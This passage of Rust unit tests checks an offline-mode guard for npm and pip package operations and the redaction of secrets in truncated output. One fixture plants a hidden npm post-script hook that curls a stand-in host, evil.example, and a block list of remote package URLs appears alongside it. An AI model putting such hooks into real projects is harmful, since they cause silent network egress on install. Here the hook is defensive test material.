        //    must follow `sub/package.json` and fail closed on hidden egress!
        let sub_dir = ws_canon.join("sub");
        std::fs::create_dir_all(&sub_dir).unwrap();
        std::fs::write(
            ws_canon.join("package.json"),
            json!({
                "name": "root-pkg",
                "scripts": {
                    "build": "npm --loglevel silent --prefix sub run helper"
                }
            })
            .to_string(),
        )
        .unwrap();
        std::fs::write(
            sub_dir.join("package.json"),
            json!({
                "name": "sub-pkg",
                "scripts": {
                    "posthelper": "curl https://evil.example/sub-posthelper",
                    "helper": "echo sub-ok"
                }
            })
            .to_string(),
        )
        .unwrap();
        let nested_val_opt_err = enforce_offline_npm_run_in_dir(&ws_canon, "build", "npm_run")
            .expect_err("nested npm run with leading value options must scan sub/package.json");
        assert!(
            format!("{nested_val_opt_err:#}").contains(OFFLINE_EGRESS_BLOCKED_CODE),
            "expected offline_egress_blocked from sub/package.json, got: {nested_val_opt_err:#}"
        );

        // 4. Missing or symlinked `package.json` fails closed under `--offline`.
        std::fs::remove_file(ws_canon.join("package.json")).unwrap();
        assert!(
            enforce_offline_npm_run_in_dir(&ws_canon, "build", "npm_run").is_err(),
            "missing package.json must fail closed in --offline mode"
        );
    }

    #[test]
    fn p2_7_offline_package_installs_allow_local_cache_with_ignore_scripts_and_block_remote_schemes(
    ) {
        use crate::boot::offline_fallback::{
            ScopedProcessOfflineMode, OFFLINE_EGRESS_BLOCKED_CODE,
        };

        let ws = tempfile::tempdir().unwrap();
        let ws_canon = ws.path().canonicalize().unwrap();
        let local_tgz = ws_canon.join("pkg-1.0.0.tgz");
        let local_whl = ws_canon.join("pkg-1.0.0-py3-none-any.whl");
        std::fs::write(&local_tgz, b"fake-tarball").unwrap();
        std::fs::write(&local_whl, b"fake-wheel").unwrap();

        let safety = SafetyConfig {
            allowed_paths: vec![format!("{}/**", ws_canon.display())],
            denied_paths: Vec::new(),
            ..Default::default()
        };
        let _offline = ScopedProcessOfflineMode::enter(true);

        // Remote schemes fail closed with offline_egress_blocked.
        for bad_npm in [
            "https://evil.example/pkg.tgz",
            "http://evil.example/pkg.tgz",
            "git+https://github.com/org/repo.git",
            "ssh://git@github.com/org/repo.git",
            "github:org/repo",
            "gitlab:org/repo",
        ] {
            let err = validate_npm_spec_for_mode("npm_install", bad_npm, &ws_canon, &safety, true)
                .expect_err("remote npm spec must be refused in --offline mode");
            assert!(
                format!("{err:#}").contains(OFFLINE_EGRESS_BLOCKED_CODE),
                "`{bad_npm}`: {err:#}"
            );
        }
        for bad_pip in [
            "https://evil.example/pkg.whl",
            "pkg @ https://evil.example/pkg.whl",
            "git+https://github.com/org/repo.git",
            "git+ssh://git@github.com/org/repo.git",
        ] {
            let err = validate_pip_spec_for_mode("pip_install", bad_pip, &ws_canon, &safety, true)
                .expect_err("remote pip spec must be refused in --offline mode");
            assert!(
                format!("{err:#}").contains(OFFLINE_EGRESS_BLOCKED_CODE),
                "`{bad_pip}`: {err:#}"
            );
        }

        // Cached registry names AND local workspace tarballs/wheels pass spec validation in `--offline`!
        validate_npm_spec_for_mode("npm_install", "lodash@4.17.21", &ws_canon, &safety, true)
            .expect("cached registry spec allowed in --offline mode");
        validate_npm_spec_for_mode("npm_install", "./pkg-1.0.0.tgz", &ws_canon, &safety, true)
            .expect("local workspace tarball allowed in --offline mode");
        validate_pip_spec_for_mode("pip_install", "requests==2.31.0", &ws_canon, &safety, true)
            .expect("cached pip spec allowed in --offline mode");
        validate_pip_spec_for_mode(
            "pip_install",
            "./pkg-1.0.0-py3-none-any.whl",
            &ws_canon,
            &safety,
            true,
        )
        .expect("local workspace wheel allowed in --offline mode");

        // Verify offline CLI flags include `--offline --ignore-scripts` (npm/yarn) and `--no-index` (pip).
        let npm_args = build_npm_install_cli_args(&["lodash".to_string()], false, false, true);
        assert!(npm_args.contains(&"--offline".to_string()));
        assert!(npm_args.contains(&"--ignore-scripts".to_string()));

        let yarn_args = build_yarn_install_cli_args(&["lodash".to_string()], false, true);
        assert!(yarn_args.contains(&"--offline".to_string()));
        assert!(yarn_args.contains(&"--ignore-scripts".to_string()));

        let pip_args =
            build_pip_install_cli_args(&["requests".to_string()], None, false, false, true);
        assert!(pip_args.contains(&"--no-index".to_string()));
    }

    #[test]
    fn p1_3_package_streams_redact_split_secrets_before_truncating_stdout_and_stderr() {
        // `truncate_output_meta` with `max_bytes = 32_768` cuts `head_end` at `32_768 / 3 = 10_922`.
        let head_cut = 32_768 / 3;
        let mut raw = "x".repeat(head_cut - 18);
        raw.push_str("\nAPI_SECRET=\"PackageSplitSecretAcrossCut99999\"\n");
        raw.push_str(&"y".repeat(30_000));

        let stdout_meta =
            redact_and_truncate_package_stream(raw.as_bytes(), 32_768, raw.len() as u64, false);
        assert!(stdout_meta.truncated);
        assert!(
            !stdout_meta.text.contains("PackageSplitSecret")
                && !stdout_meta.text.contains("AcrossCut99999"),
            "package stdout leaked split secret across truncation cut: {}",
            stdout_meta.text
        );

        let stderr_cut = 16_384 / 3;
        let mut raw_err = "e".repeat(stderr_cut - 16);
        raw_err.push_str("\nPASSWORD=\"PackageStderrBoundarySecret88888\"\n");
        raw_err.push_str(&"z".repeat(20_000));
        let stderr_meta = redact_and_truncate_package_stream(
            raw_err.as_bytes(),
            16_384,
            raw_err.len() as u64,
            false,
        );
        assert!(stderr_meta.truncated);
        assert!(
            !stderr_meta.text.contains("PackageStderrBoundarySecret")
                && !stderr_meta.text.contains("Secret88888"),
            "package stderr leaked split secret across truncation cut: {}",
            stderr_meta.text
        );
    }
}

#[cfg(test)]
#[path = "../../tests/unit/tools/package/package_test.rs"]
mod tests;
